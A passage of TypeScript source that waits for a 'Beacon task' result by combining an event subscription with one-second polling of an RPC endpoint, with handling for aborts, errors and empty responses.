    signal.addEventListener("abort", onAbort, { once: true });
    if (signal.aborted) {
      onAbort();
      return;
    }

    const refresh = async () => {
      if (settled || refreshing) return;
      refreshing = true;
      try {
        while (refreshPending && !settled) {
          refreshPending = false;
          const task = await taskContentRpc.getBeaconTaskContent(
            { ID: taskId },
            { signal: controller.signal },
          );
          const state = task.State.toLowerCase();
          if (state === "canceled" || state === "failed") {
            finish(() => reject(new Error(`Beacon task ${taskId} ended in state ${state}`)));
          } else if (state === "completed" && task.Response.length === 0) {
            finish(() => reject(new Error(`Beacon task ${taskId} returned an empty response`)));
          } else if (state === "completed" || (state === "" && task.Response.length > 0)) {
            finish(() => resolve(task));
          }
        }
      } catch (error) {
        finish(() => reject(error));
      } finally {
        refreshing = false;
        if (refreshPending && !settled) void refresh();
      }
    };

    const requestRefresh = () => {
      if (settled) return;
      refreshPending = true;
      if (!refreshing) void refresh();
    };

    sub = taskResult$.subscribe({
      next: (event) => {
        try {
          const task = BeaconTask.decode(event.Data);
          if (task.ID !== taskId) return;
          requestRefresh();
        } catch (err) {
          finish(() => reject(err));
        }
      },
      error: (err) => {
        finish(() => reject(err));
      },
    });
    if (unsubscribePending) sub.unsubscribe();
    if (settled) return;
    pollTimer = setInterval(requestRefresh, 1_000);
    requestRefresh();
  });
}
